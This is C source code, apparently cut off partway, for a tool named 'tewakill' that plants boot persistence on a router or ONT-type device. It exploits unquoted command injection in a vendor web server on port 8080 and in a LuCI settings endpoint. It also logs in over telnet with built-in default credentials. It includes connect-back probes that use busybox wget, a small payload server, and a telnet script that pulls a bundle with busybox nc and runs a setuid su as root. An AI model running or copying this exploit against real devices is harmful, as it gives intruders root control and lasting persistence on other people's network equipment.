/* SPDX-License-Identifier: AGPL-3.0-or-later */
/*
 * tewakill - install/uninstall boot persistence over 8080 vendor RCE,
 *            LuCI admin RCE, or telnet.
 *
 * install:   pull the embedded bundle, install /etc/rc.local + overlay,
 *            activate su/dropbear.
 * uninstall: remove the autostart files and /data/su.
 *
 * Build:  make                 (bundle is embedded as raw data)
 * Usage:  ./tewakill install [target-ip]
 *         ./tewakill uninstall [target-ip]
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <ctype.h>
#include <errno.h>
#include <fcntl.h>
#include <netdb.h>
#include <netinet/in.h>
#include <poll.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/time.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

/* Persistence bundle (scripts + su). */
extern const unsigned char _binary_persist_blob_tar_gz_start[];
extern const unsigned char _binary_persist_blob_tar_gz_end[];

#define FIELD_DEFAULT  "sys.hostname"
#define CONFIG_DEFAULT "system"
#define SSH_PORT      22
#define TELNET_PORT   23
#define VENDOR_PORT   8080
#define ONT_ROOT      "/opt/upt/apps/apps"
#define ONT_DIR       ONT_ROOT "/opt/tewakill"
#define ONT_SU        ONT_DIR "/su"

struct ctx {
    char host[64];
    char ip[64];
    int port;
    int vendor_port;
    int rce_8080;
    char cookie[256];
    char token[64];
    const char *field;
    const char *config;
    int verbose;
};

static void die(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
    fputc('\n', stderr);
    exit(1);
}

static void dbg(const struct ctx *c, const char *fmt, ...)
{
    va_list ap;

    if (!c->verbose)
        return;
    va_start(ap, fmt);
    vfprintf(stderr, fmt, ap);
    va_end(ap);
    fputc('\n', stderr);
}

/* ---------- small helpers ---------- */

static int connect_to(const char *ip, int port, int timeout)
{
    struct sockaddr_in sa;
    struct pollfd pfd;
    int fd, flags, rc;

    fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0)
        return -1;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_port = htons((uint16_t)port);
    if (inet_pton(AF_INET, ip, &sa.sin_addr) != 1) {
        close(fd);
        return -1;
    }
    flags = fcntl(fd, F_GETFL, 0);
    fcntl(fd, F_SETFL, flags | O_NONBLOCK);
    rc = connect(fd, (struct sockaddr *)&sa, sizeof(sa));
    if (rc != 0 && errno != EINPROGRESS) {
        close(fd);
        return -1;
    }
    pfd.fd = fd;
    pfd.events = POLLOUT;
    rc = poll(&pfd, 1, timeout * 1000);
    if (rc <= 0) {
        close(fd);
        return -1;
    }
    {
        int err = 0;
        socklen_t len = sizeof(err);

        getsockopt(fd, SOL_SOCKET, SO_ERROR, &err, &len);
        if (err) {
            close(fd);
            return -1;
        }
    }
    fcntl(fd, F_SETFL, flags);
    return fd;
}

static int write_all(int fd, const void *buf, size_t len)
{
    const char *p = buf;

    while (len) {
        ssize_t n = send(fd, p, len, MSG_NOSIGNAL);

        if (n <= 0) {
            if (n < 0 && errno == EINTR)
                continue;
            return -1;
        }
        p += n;
        len -= (size_t)n;
    }
    return 0;
}

static int read_all(int fd, char **out, size_t *outlen, int timeout)
{
    size_t cap = 65536, len = 0;
    char *buf = malloc(cap + 1);

    if (!buf)
        return -1;
    for (;;) {
        struct pollfd pfd = { fd, POLLIN, 0 };
        ssize_t n;

        if (poll(&pfd, 1, timeout * 1000) <= 0)
            break;
        if (len == cap) {
            char *nb;

            cap *= 2;
            nb = realloc(buf, cap + 1);
            if (!nb) {
                free(buf);
                return -1;
            }
            buf = nb;
        }
        n = recv(fd, buf + len, cap - len, 0);
        if (n <= 0)
            break;
        len += (size_t)n;
        if (len > 4 * 1024 * 1024)
            break;
    }
    buf[len] = '\0';
    *out = buf;
    *outlen = len;
    return 0;
}

static int urlenc_append(char **buf, size_t *len, size_t *cap, const char *s)
{
    static const char hex[] = "0123456789ABCDEF";

    for (; *s; s++) {
        unsigned char ch = (unsigned char)*s;

        if (isalnum(ch) || ch == '-' || ch == '_' || ch == '.' || ch == '~') {
            if (*len + 2 > *cap) {
                *cap = *cap * 2 + 256;
                *buf = realloc(*buf, *cap);
            }
            (*buf)[(*len)++] = (char)ch;
        } else {
            if (*len + 4 > *cap) {
                *cap = *cap * 2 + 256;
                *buf = realloc(*buf, *cap);
            }
            (*buf)[(*len)++] = '%';
            (*buf)[(*len)++] = hex[ch >> 4];
            (*buf)[(*len)++] = hex[ch & 15];
        }
    }
    (*buf)[*len] = '\0';
    return 0;
}

static char *urlenc(const char *s)
{
    size_t len = 0, cap = strlen(s) * 3 + 16;
    char *buf = malloc(cap);

    if (!buf)
        die("out of memory");
    buf[0] = '\0';
    urlenc_append(&buf, &len, &cap, s);
    return buf;
}

/* ---------- HTTP ---------- */

struct http {
    int status;
    char *body;
    size_t bodylen;
    char location[512];
    char setcookie[256];
};

static const char *find_header(const char *hdr, const char *name)
{
    size_t nlen = strlen(name);
    const char *p = hdr;

    while (p && *p) {
        const char *eol = strstr(p, "\r\n");
        size_t l = eol ? (size_t)(eol - p) : strlen(p);

        if (l > nlen && !strncasecmp(p, name, nlen) && p[nlen] == ':') {
            const char *v = p + nlen + 1;

            while (*v == ' ' || *v == '\t')
                v++;
            return v;
        }
        if (!eol)
            break;
        p = eol + 2;
    }
    return NULL;
}

static void header_value(const char *hdr, const char *name, char *dst, size_t dstlen)
{
    const char *v = find_header(hdr, name);
    size_t n;

    dst[0] = '\0';
    if (!v)
        return;
    n = strcspn(v, "\r\n");
    if (n >= dstlen)
        n = dstlen - 1;
    memcpy(dst, v, n);
    dst[n] = '\0';
}

static int chunked_decode(char *body, size_t len, char **out, size_t *outlen)
{
    char *src = body, *end = body + len;
    char *dst = malloc(len + 1);
    size_t used = 0;

    if (!dst)
        return -1;
    while (src < end) {
        char *nl;
        unsigned long sz;

        sz = strtoul(src, &nl, 16);
        if (nl == src || sz == 0)
            break;
        if (nl[0] == '\r' && nl[1] == '\n')
            nl += 2;
        else if (nl[0] == '\n')
            nl += 1;
        else
            break;
        if ((size_t)(end - nl) < sz)
            sz = (size_t)(end - nl);
        memcpy(dst + used, nl, sz);
        used += sz;
        src = nl + sz;
        if (src[0] == '\r' && src[1] == '\n')
            src += 2;
        else if (src[0] == '\n')
            src += 1;
    }
    dst[used] = '\0';
    *out = dst;
    *outlen = used;
    return 0;
}

static int http_req(struct ctx *c, const char *method, const char *path,
                    const char *body, struct http *r)
{
    char req[4096];
    char *raw = NULL;
    size_t rawlen = 0;
    int fd, n;
    char *hdr_end;

    memset(r, 0, sizeof(*r));
    fd = connect_to(c->ip, c->port, 10);
    if (fd < 0) {
        fprintf(stderr, "[-] connect %s:%d: %s\n", c->ip, c->port, strerror(errno));
        return -1;
    }
    n = snprintf(req, sizeof(req),
                 "%s %s HTTP/1.1\r\n"
                 "Host: %s\r\n"
                 "User-Agent: tewakill/1.0\r\n"
                 "Accept: */*\r\n"
                 "Connection: close\r\n"
                 "%s%s%s"
                 "%s"
                 "Content-Length: %zu\r\n"
                 "\r\n",
                 method, path, c->host,
                 c->cookie[0] ? "Cookie: " : "",
                 c->cookie[0] ? c->cookie : "",
                 c->cookie[0] ? "\r\n" : "",
                 body ? "Content-Type: application/x-www-form-urlencoded\r\n" : "",
                 body ? strlen(body) : 0);
    if (n < 0 || (size_t)n >= sizeof(req)) {
        close(fd);
        return -1;
    }
    if (write_all(fd, req, (size_t)n) != 0 ||
        (body && write_all(fd, body, strlen(body)) != 0)) {
        close(fd);
        return -1;
    }
    if (read_all(fd, &raw, &rawlen, 30) != 0) {
        close(fd);
        return -1;
    }
    close(fd);

    dbg(c, "[http] %s %s -> %zu bytes", method, path, rawlen);
    hdr_end = strstr(raw, "\r\n\r\n");
    if (!hdr_end) {
        free(raw);
        return -1;
    }
    {
        const char *sp = strchr(raw, ' ');
        char *tmp;

        r->status = sp ? atoi(sp + 1) : 0;
        *hdr_end = '\0';
        header_value(raw, "Location", r->location, sizeof(r->location));
        header_value(raw, "Set-Cookie", r->setcookie, sizeof(r->setcookie));
        tmp = strdup(raw);
        *hdr_end = '\r';
        if (!tmp) {
            free(raw);
            return -1;
        }
        if (strcasestr(tmp, "Transfer-Encoding: chunked") ||
            strcasestr(tmp, "transfer-encoding: chunked")) {
            if (chunked_decode(hdr_end + 4, rawlen - (size_t)(hdr_end + 4 - raw),
                               &r->body, &r->bodylen) != 0) {
                free(tmp);
                free(raw);
                return -1;
            }
        } else {
            size_t off = (size_t)(hdr_end + 4 - raw);

            r->bodylen = rawlen - off;
            r->body = malloc(r->bodylen + 1);
            if (!r->body) {
                free(tmp);
                free(raw);
                return -1;
            }
            memcpy(r->body, hdr_end + 4, r->bodylen);
            r->body[r->bodylen] = '\0';
        }
        free(tmp);
    }
    free(raw);
    return 0;
}

static int http_get(struct ctx *c, const char *path, struct http *r)
{
    int i;

    for (i = 0; i < 5; i++) {
        if (http_req(c, "GET", path, NULL, r) != 0)
            return -1;
        if (r->status < 300 || r->status >= 400 || !r->location[0])
            return 0;
        dbg(c, "[http] redirect %s", r->location);
        path = r->location;
        free(r->body);
        r->body = NULL;
    }
    return -1;
}

static int http_post(struct ctx *c, const char *path, const char *body,
                     struct http *r)
{
    return http_req(c, "POST", path, body, r);
}

static int extract_token(const char *body, char *out, size_t outlen)
{
    const char *p = body;

    while ((p = strstr(p, "token")) != NULL) {
        const char *q = p + 5;
        int i;

        while (*q == ' ' || *q == '\t' || *q == '\'')
            q++;
        if (*q != ':' && *q != '=')
            goto next;
        q++;
        while (*q == ' ' || *q == '\t' || *q == '\'' ||
               *q == '"' || *q == '>')
            q++;
        for (i = 0; i < 32; i++)
            if (!isxdigit((unsigned char)q[i]))
                break;
        if (i == 32) {
            if (outlen < 33)
                return -1;
            memcpy(out, q, 32);
            out[32] = '\0';
            return 0;
        }
next:
        p += 5;
    }
    return -1;
}

static int luci_login(struct ctx *c, const char *user, const char *pass)
{
    char *ub = urlenc(user), *pb = urlenc(pass);
    char *body;
    struct http r;
    size_t blen = strlen(ub) + strlen(pb) + 32;
    int ok = 0;

    body = malloc(blen);
    if (!body)
        die("out of memory");
    snprintf(body, blen, "username=%s&psd=%s", ub, pb);
    free(ub);
    free(pb);

    if (http_post(c, "/cgi-bin/luci", body, &r) != 0) {
        free(body);
        return -1;
    }
    free(body);

    if (r.setcookie[0]) {
        const char *v = r.setcookie;

        if (!strncasecmp(v, "sysauth=", 8)) {
            size_t n = strcspn(v + 8, ";, ");

            if (n >= sizeof(c->cookie) - 9)
                n = sizeof(c->cookie) - 10;
            snprintf(c->cookie, sizeof(c->cookie), "sysauth=%.*s",
                     (int)n, v + 8);
            ok = 1;
        }
    }
    if (!ok) {
        fprintf(stderr, "[-] login rejected (HTTP %d). Wrong password or "
                        "locked for 60s after 3 failures.\n", r.status);
    } else {
        dbg(c, "[+] cookie %s", c->cookie);
    }
    free(r.body);
    return ok ? 0 : -1;
}

static int luci_token(struct ctx *c)
{
    static const char *paths[] = {
        "/cgi-bin/luci",
        "/cgi-bin/luci/admin",
        "/cgi-bin/luci/admin/settings/status",
    };
    size_t i;

    for (i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        struct http r;

        if (http_get(c, paths[i], &r) != 0)
            continue;
        if (r.status == 200 && r.body &&
            extract_token(r.body, c->token, sizeof(c->token)) == 0) {
            dbg(c, "[+] token %s (from %s)", c->token, paths[i]);
            free(r.body);
            return 0;
        }
        free(r.body);
    }
    return -1;
}

/* value = x;<cmd>;#  -> closes uci set and comments out the rest */
static int luci_rce(struct ctx *c, const char *cmd)
{
    char *vb, *tb, *cb = NULL, *body;
    struct http r;
    size_t blen;
    int rc;

    tb = urlenc(c->token);
    {
        char *tmp = malloc(strlen(cmd) + 8);

        if (!tmp)
            die("out of memory");
        snprintf(tmp, strlen(cmd) + 8, "x;%s;#", cmd);
        if (strlen(tmp) > 63 && c->verbose)
            fprintf(stderr, "[!] injection value %zu bytes > 63, target may "
                            "truncate it\n", strlen(tmp));
        vb = urlenc(tmp);
        free(tmp);
    }
    /*
     * setAppParas takes config=<file> and matches the other key against
     * <section>.<option> inside /etc/config/<file>.  The command must be
     * the value of a real option, not of config itself.
     */
    if (c->config && *c->config && strcmp(c->field, "config") != 0)
        cb = urlenc(c->config);
    blen = strlen(tb) + strlen(c->field) + strlen(vb) +
           (cb ? strlen(cb) : 0) + 64;
    body = malloc(blen);
    if (!body)
        die("out of memory");
    if (cb)
        snprintf(body, blen, "token=%s&config=%s&%s=%s",
                 tb, cb, c->field, vb);
    else
        snprintf(body, blen, "token=%s&%s=%s", tb, c->field, vb);
    free(tb);
    free(cb);
    free(vb);

    dbg(c, "[rce] %s", cmd);
    rc = http_post(c, "/cgi-bin/luci/admin/appconfig/setAppParas", body, &r);
    free(body);
    if (rc != 0)
        return -1;
    if (r.status == 403) {
        fprintf(stderr, "[-] 403: token/session rejected\n");
        free(r.body);
        return -1;
    }
    dbg(c, "[rce] HTTP %d", r.status);
    if (c->verbose && r.body && r.bodylen)
        dbg(c, "[rce] body: %.*s", (int)r.bodylen, r.body);
    free(r.body);
    return 0;
}

/* ---------- vendor httpd on 8080 ---------- */

/*
 * Authenticated command execution in the vendor httpd (smd :8080):
 *
 *   GET /createNewFolder.json?sessionKey=1&directoryname=/tmp;<cmd>;
 *    -> cgiJson_createNewFolder -> doSystemCmd("mkdir %s") -> system()
 *
 * The value is not shell-quoted.  The command runs as host root.  The
 * vendor daemon binds the session to the client IP; log in through
 * /login.cgi with useradmin first.  After that the sessionKey parameter is
 * ignored, so sessionKey=1 is just a compatibility placeholder.
 */
static double now_ms(void)
{
    struct timeval tv;

    gettimeofday(&tv, NULL);
    return (double)tv.tv_sec * 1000.0 + (double)tv.tv_usec / 1000.0;
}

static int vendor_rce(struct ctx *c, const char *cmd)
{
    char *value, *enc, *path;
    struct http r;
    size_t n;
    int old, rc;

    n = strlen(cmd) + 16;
    value = malloc(n);
    if (!value)
        die("out of memory");
    snprintf(value, n, "/tmp;%s;", cmd);
    enc = urlenc(value);
    free(value);

    n = strlen(enc) + 128;
    path = malloc(n);
    if (!path)
        die("out of memory");
    snprintf(path, n, "/createNewFolder.json?sessionKey=1&directoryname=%s",
             enc);
    free(enc);

    old = c->port;
    c->port = c->vendor_port;
    dbg(c, "[8080] %s", cmd);
    rc = http_get(c, path, &r);
    c->port = old;
    free(path);
    if (rc != 0)
        return -1;
    if (r.status != 200) {
        fprintf(stderr, "[-] 8080 HTTP %d\n", r.status);
        free(r.body);
        return -1;
    }
    if (!r.body || !strstr(r.body, "success")) {
        if (c->verbose && r.body && r.bodylen)
            dbg(c, "[8080] body: %.*s", (int)r.bodylen, r.body);
        free(r.body);
        return -1;
    }
    free(r.body);
    return 0;
}

static int rce_exec(struct ctx *c, const char *cmd)
{
    if (c->rce_8080)
        return vendor_rce(c, cmd);
    return luci_rce(c, cmd);
}

/* Establish the vendor 8080 session.  The login socket does not set a
 * cookie; the daemon keeps the session keyed by the client IP, so a POST
 * to login.cgi followed by main.html is enough. */
static int vendor_login(struct ctx *c, const char *pass)
{
    char *pb, *body;
    struct http r;
    int old, rc;
    size_t blen;

    if (connect_to(c->ip, c->vendor_port, 2) < 0)
        return -1;
    pb = urlenc(pass);
    blen = strlen(pb) + 64;
    body = malloc(blen);
    if (!body)
        die("out of memory");
    snprintf(body, blen, "username=useradmin&password=%s", pb);
    free(pb);

    old = c->port;
    c->port = c->vendor_port;
    dbg(c, "[8080] login useradmin");
    rc = http_post(c, "/login.cgi", body, &r);
    free(body);
    if (rc != 0 || r.status != 200) {
        c->port = old;
        free(r.body);
        return -1;
    }
    free(r.body);
    r.body = NULL;

    rc = http_get(c, "/main.html", &r);
    if (rc != 0) {
        c->port = old;
        return -1;
    }
    free(r.body);
    c->port = old;
    return 0;
}

/*
 * The vendor handler runs system() synchronously, so "sleep 2" turns into a
 * timing oracle.  This avoids side effects and does not need a callback.
 */
static int probe_8080(struct ctx *c)
{
    double t0, t1;
    int fd;

    if (c->vendor_port <= 0)
        return -1;
    fd = connect_to(c->ip, c->vendor_port, 2);
    if (fd < 0)
        return -1;
    close(fd);

    t0 = now_ms();
    if (vendor_rce(c, "sleep 2") != 0)
        return -1;
    t1 = now_ms();
    dbg(c, "[8080] probe %.0f ms", t1 - t0);
    if (t1 - t0 < 1500.0)
        return -1;
    printf("[+] 8080 vendor RCE (sessionKey=1)\n");
    return 0;
}

/* ---------- local file server ---------- */

static int make_listener(const char *bindip, int *port)
{
    struct sockaddr_in sa;
    socklen_t sl = sizeof(sa);
    int fd, one = 1;

    fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0)
        return -1;
    setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_port = htons((uint16_t)*port);
    if (bindip && *bindip && strcmp(bindip, "0.0.0.0") != 0) {
        if (inet_pton(AF_INET, bindip, &sa.sin_addr) != 1) {
            close(fd);
            return -1;
        }
    } else {
        sa.sin_addr.s_addr = htonl(INADDR_ANY);
    }
    if (bind(fd, (struct sockaddr *)&sa, sizeof(sa)) != 0 ||
        listen(fd, 8) != 0 || getsockname(fd, (struct sockaddr *)&sa, &sl) != 0) {
        close(fd);
        return -1;
    }
    *port = ntohs(sa.sin_port);
    return fd;
}

static int random_port(void)
{
    return 10000 + rand() % (65536 - 10000);
}

static int accept_timeout(int lfd, int sec)
{
    struct pollfd pfd = { lfd, POLLIN, 0 };

    if (poll(&pfd, 1, sec * 1000) <= 0)
        return -1;
    return accept(lfd, NULL, NULL);
}

static int serve_http_conn(int cfd, const unsigned char *blob, size_t blob_len)
{
    char req[4096];
    ssize_t n;
    char hdr[256];
    const char *ctype = "application/octet-stream";
    int body = 0;

    n = recv(cfd, req, sizeof(req) - 1, 0);
    if (n <= 0)
        return 0;
    req[n] = '\0';
    body = 1;
    snprintf(hdr, sizeof(hdr),
             "HTTP/1.1 200 OK\r\n"
             "Content-Type: %s\r\n"
             "Content-Length: %zu\r\n"
             "Connection: close\r\n\r\n",
             ctype, blob_len);
    if (write_all(cfd, hdr, strlen(hdr)) != 0 ||
        write_all(cfd, blob, blob_len) != 0)
        return 0;
    return body;
}

static int serve_ftp(int cfd, const unsigned char *blob, size_t blob_len)
{
    char line[512];
    int datafd = -1, pasv_port = 0;
    int served = 0, i = 0;

    write_all(cfd, "220 tewakill\r\n", 15);
    while (i < 64) {
        
        char cmd[16] = "", arg[256] = "";
        int j = 0;

        i++;
        while (j < (int)sizeof(line) - 1) {
            char ch;

            if (recv(cfd, &ch, 1, 0) != 1)
                goto out;
            if (ch == '\n')
                break;
            if (ch != '\r')
                line[j++] = ch;
        }
        line[j] = '\0';
        sscanf(line, "%15s %255[^\n]", cmd, arg);
        for (j = 0; cmd[j]; j++)
            cmd[j] = (char)toupper((unsigned char)cmd[j]);

        if (!strcmp(cmd, "USER"))
            write_all(cfd, "331 Password required\r\n", 23);
        else if (!strcmp(cmd, "PASS"))
            write_all(cfd, "230 Logged in\r\n", 15);
        else if (!strcmp(cmd, "SYST"))
            write_all(cfd, "215 UNIX Type: L8\r\n", 19);
        else if (!strcmp(cmd, "TYPE") || !strcmp(cmd, "CWD") ||
                 !strcmp(cmd, "PWD") || !strcmp(cmd, "MODE"))
            write_all(cfd, "200 OK\r\n", 8);
        else if (!strcmp(cmd, "SIZE")) {
            snprintf(line, sizeof(line), "213 %zu\r\n", blob_len);
            write_all(cfd, line, strlen(line));
        } else if (!strcmp(cmd, "PASV")) {
            struct sockaddr_in sa;
            socklen_t sl = sizeof(sa);
            char ip[32];

            if (datafd >= 0)
                close(datafd);
            pasv_port = 0;
            datafd = make_listener(NULL, &pasv_port);
            if (datafd < 0) {
                write_all(cfd, "425 no data socket\r\n", 20);
                continue;
            }
            getsockname(cfd, (struct sockaddr *)&sa, &sl);
            inet_ntop(AF_INET, &sa.sin_addr, ip, sizeof(ip));
            {
                uint32_t ipn = ntohl(sa.sin_addr.s_addr);

                snprintf(line, sizeof(line),
                         "227 Entering Passive Mode (%u,%u,%u,%u,%u,%u)\r\n",
                         (ipn >> 24) & 255, (ipn >> 16) & 255,
                         (ipn >> 8) & 255, ipn & 255,
                         pasv_port >> 8, pasv_port & 255);
            }
            write_all(cfd, line, strlen(line));
        } else if (!strcmp(cmd, "RETR") || !strcmp(cmd, "LIST")) {
            int dfd;

            if (!strcmp(cmd, "LIST")) {
                write_all(cfd, "150 Opening data connection\r\n", 29);
                dfd = accept_timeout(datafd, 10);
                if (dfd >= 0)
                    close(dfd);
                write_all(cfd, "226 Done\r\n", 10);
                continue;
            }
            if (datafd < 0) {
                write_all(cfd, "425 Use PASV first\r\n", 20);
                continue;
            }
            write_all(cfd, "150 Opening data connection\r\n", 29);
            dfd = accept_timeout(datafd, 10);
            if (dfd >= 0) {
                write_all(dfd, blob, blob_len);
                close(dfd);
                served = 1;
                write_all(cfd, "226 Transfer complete\r\n", 23);
            } else {
                write_all(cfd, "425 data connect failed\r\n", 25);
            }
            close(datafd);
            datafd = -1;
        } else if (!strcmp(cmd, "QUIT")) {
            write_all(cfd, "221 Bye\r\n", 9);
            break;
        } else {
            write_all(cfd, "502 Command not implemented\r\n", 29);
        }
    }
out:
    if (datafd >= 0)
        close(datafd);
    return served;
}

static pid_t start_server(int lfd, const char *mode, int timeout,
                          const unsigned char *blob, size_t blob_len,
                          int probe_only)
{
    pid_t pid = fork();

    if (pid != 0)
        return pid;
    signal(SIGPIPE, SIG_IGN);
    if (probe_only) {
        int c = accept_timeout(lfd, timeout);

        _exit(c >= 0 ? 0 : 1);
    }
    if (!strcmp(mode, "tcp")) {
        int c = accept_timeout(lfd, timeout);

        if (c >= 0) {
            write_all(c, blob, blob_len);
            close(c);
            _exit(0);
        }
        _exit(1);
    }
    if (!strcmp(mode, "http")) {
        time_t end = time(NULL) + timeout;
        int got = 0;

        while (time(NULL) < end) {
            int c = accept_timeout(lfd, (int)(end - time(NULL)));

            if (c < 0)
                break;
            if (serve_http_conn(c, blob, blob_len))
                got = 1;
            close(c);
            if (got)
                break;
        }
        _exit(got ? 0 : 1);
    }
    if (!strcmp(mode, "ftp")) {
        int c = accept_timeout(lfd, timeout);

        if (c >= 0) {
            int got = serve_ftp(c, blob, blob_len);

            close(c);
            _exit(got ? 0 : 1);
        }
        _exit(1);
    }
    _exit(1);
}

static int wait_child(pid_t pid, int timeout)
{
    int st = -1;
    time_t end = time(NULL) + timeout;

    while (time(NULL) <= end) {
        pid_t w = waitpid(pid, &st, WNOHANG);

        if (w == pid)
            return (WIFEXITED(st) && WEXITSTATUS(st) == 0) ? 0 : 1;
        if (w < 0)
            return 1;
        usleep(100 * 1000);
    }
    kill(pid, SIGKILL);
    waitpid(pid, &st, 0);
    return 1;
}

static int firewall_rule(const char *ip, int port, int add)
{
    struct in_addr a;
    char cmd[256];

    if (geteuid() != 0)
        return -1;
    if (!ip || !*ip || inet_pton(AF_INET, ip, &a) != 1)
        return -1;
    if (port <= 0 || port > 65535)
        return -1;
    snprintf(cmd, sizeof(cmd),
             "iptables %s INPUT -s %s -p tcp --dport %d -j ACCEPT "
             ">/dev/null 2>&1",
             add ? "-I" : "-D", ip, port);
    return system(cmd);
}

static int probe_target(struct ctx *c, const char *advert, int port, int timeout,
                        int quiet)
{
    int lfd, got;
    pid_t pid;
    char cmd[256];

    if (port == 0) {
        int tries;

        for (tries = 0; tries < 20; tries++) {
            port = random_port();
            lfd = make_listener(NULL, &port);
            if (lfd >= 0)
                break;
        }
    } else {
        lfd = make_listener(NULL, &port);
    }
    if (lfd < 0)
        return -1;
    firewall_rule(c->ip, port, 1);
    pid = start_server(lfd, "http", timeout, NULL, 0, 0);
    close(lfd);
    if (pid < 0) {
        firewall_rule(c->ip, port, 0);
        return -1;
    }
    snprintf(cmd, sizeof(cmd),
             "/bin/busybox wget -O /dev/null http://%s:%d",
             advert, port);
    dbg(c, "[probe] %s", cmd);
    luci_rce(c, cmd);
    got = wait_child(pid, timeout);
    firewall_rule(c->ip, port, 0);
    if (got == 0) {
        if (!quiet)
            printf("[+] injection field '%s' works\n", c->field);
        return 0;
    }
    if (!quiet)
        printf("[-] injection field '%s' did not connect back\n", c->field);
    return -1;
}

static const struct {
    const char *config;
    const char *field;
} probe_keys[] = {
    { "system", "sys.hostname" },
    { "system", "sys.timezone" },
    { "system", "sys.log_level" },
    { "system", "sys.log_size" },
    { "system", "sys.enabled" },
    { "system", "ntp.enabled" },
    { "luci", "main.lang" },
    { "cloudclient", "global.WANIPAddr" },
    { "cloudclient", "server.address" },
    { "opmaintain", "global.wanprobeintval" },
    { "opmaintain", "securityroute.brokeraddr" },
    { "uhttpd", "main.realm" },
    { "system", "hostname" },
    { "system", "timezone" },
    { "test", "main.max_connections" },
};

static int probe_auto(struct ctx *c, const char *advert, int timeout)
{
    size_t i;

    for (i = 0; i < sizeof(probe_keys) / sizeof(probe_keys[0]); i++) {
        c->config = probe_keys[i].config;
        c->field = probe_keys[i].field;
        dbg(c, "[probe] trying %s.%s", c->config, c->field);
        if (probe_target(c, advert, 0, timeout, 1) == 0) {
            printf("[+] injection key %s.%s works\n", c->config, c->field);
            return 0;
        }
    }
    fprintf(stderr, "[-] no injection key worked\n");
    fprintf(stderr, "[-] target must reach %s; check routing/firewall\n",
            advert);
    return -1;
}

static int wait_port(const char *ip, int port, int timeout)
{
    time_t end = time(NULL) + timeout;

    while (time(NULL) <= end) {
        int fd = connect_to(ip, port, 2);

        if (fd >= 0) {
            close(fd);
            return 0;
        }
        usleep(300 * 1000);
    }
    return -1;
}


static int tn_expect(int fd, const char *needle, const char *fail,
                    int timeout)
{
    char buf[65536];
    size_t len = 0;
    int iac = 0, opt = 0, sb = 0;
    time_t end = time(NULL) + timeout;

    buf[0] = '\0';
    while (time(NULL) <= end) {
        struct pollfd pfd = { fd, POLLIN, 0 };
        unsigned char tmp[2048];
        ssize_t n;
        int i;

        if (poll(&pfd, 1, 500) <= 0)
            continue;
        n = recv(fd, tmp, sizeof(tmp), 0);
        if (n <= 0)
            return -1;
        for (i = 0; i < n; i++) {
            unsigned char b = tmp[i];

            if (sb) {
                if (b == 240)
                    sb = 0;
                continue;
            }
            if (opt) {
                unsigned char reply[3] = { 255, 254, b };

                if (opt == 253)
                    reply[1] = 252;
                else if (opt != 251)
                    reply[1] = 0;
                if (reply[1])
                    (void)write_all(fd, (const char *)reply, 3);
                opt = 0;
                continue;
            }
            if (iac) {
                iac = 0;
                if (b == 255) {
                    if (len + 1 < sizeof(buf))
                        buf[len++] = (char)b;
                } else if (b == 250) {
                    sb = 1;
                } else if (b == 253 || b == 254 || b == 251 || b == 252) {
                    opt = b;
                }
                continue;
            }
            if (b == 255) {
                iac = 1;
                continue;
            }
            if (b == '\0')
                continue;
            if (len + 1 < sizeof(buf))
                buf[len++] = (char)b;
        }
        buf[len] = '\0';
        if (strstr(buf, needle)) {
            if (getenv("TK_DEBUG"))
                fprintf(stderr, "[tn] match %s in: %s\n", needle, buf);
            return 0;
        }
        if (fail && strstr(buf, fail)) {
            if (getenv("TK_DEBUG"))
                fprintf(stderr, "[tn] fail %s in: %s\n", fail, buf);
            return 1;
        }
    }
    return -1;
}

static int tn_write(int fd, const char *s)
{
    return write_all(fd, s, strlen(s));
}

static int tn_login(int fd)
{
    const char *user = getenv("ONT_USER");
    const char *pass = getenv("ONT_PASS");

    if (!user || !*user)
        user = "telnetuser";
    if (!pass || !*pass)
        pass = "telnetuser";
    if (tn_expect(fd, "Login:", NULL, 10) != 0)
        return -1;
    if (tn_write(fd, user) != 0 || tn_write(fd, "\n") != 0)
        return -1;
    if (tn_expect(fd, "Password:", NULL, 10) != 0)
        return -1;
    if (tn_write(fd, pass) != 0 || tn_write(fd, "\n") != 0)
        return -1;
    (void)tn_expect(fd, "$", NULL, 5);
    return 0;
}

static int telnet_install(struct ctx *c, const char *advert,
                          unsigned char *blob, size_t blob_len,
                          int port, int timeout, const char *listenip)
{
    int lfd, tfd;
    pid_t spid;

    if (port == 0) {
        int tries;

        for (tries = 0; tries < 20; tries++) {
            port = random_port();
            lfd = make_listener(listenip, &port);
            if (lfd >= 0)
                break;
        }
    } else {
        lfd = make_listener(listenip, &port);
    }
    if (lfd < 0)
        return -1;

    firewall_rule(c->ip, port, 1);
    spid = start_server(lfd, "tcp", timeout, blob, blob_len, 0);
    close(lfd);
    if (spid < 0) {
        firewall_rule(c->ip, port, 0);
        return -1;
    }

    tfd = connect_to(c->host, TELNET_PORT, 5);
    if (tfd < 0 || tn_login(tfd) != 0) {
        if (tfd >= 0)
            close(tfd);
        kill(spid, SIGKILL);
        waitpid(spid, NULL, 0);
        firewall_rule(c->ip, port, 0);
        return -1;
    }

    tn_write(tfd,
             "TK=/var/tmp/tk\n"
             "[ -w /var/tmp ] || TK=/var/tk\n"
             "/bin/busybox rm -rf \"$TK\" \"$TK.tgz\"\n"
             "/bin/busybox mkdir -p \"$TK\"\n"
             "/bin/busybox nc ");
    {
        char line[256];

        snprintf(line, sizeof(line), "%s %d >\"$TK.tgz\"\n", advert, port);
        tn_write(tfd, line);
    }
    tn_write(tfd,
             "/bin/busybox tar xzf \"$TK.tgz\" -C \"$TK\"\n"
             "/bin/busybox chmod 755 \"$TK/su\"\n"
             "if [ -x " ONT_SU " ] && [ -u " ONT_SU " ]; then\n"
             "  " ONT_SU " -c \"sh $TK/install-host.sh\"\n"
             "else\n"
             "  \"$TK/su\" -c \"sh $TK/install-host.sh\"\n"
             "fi\n"
             "if [ -u " ONT_SU " ] && [ -L /data/su ]"
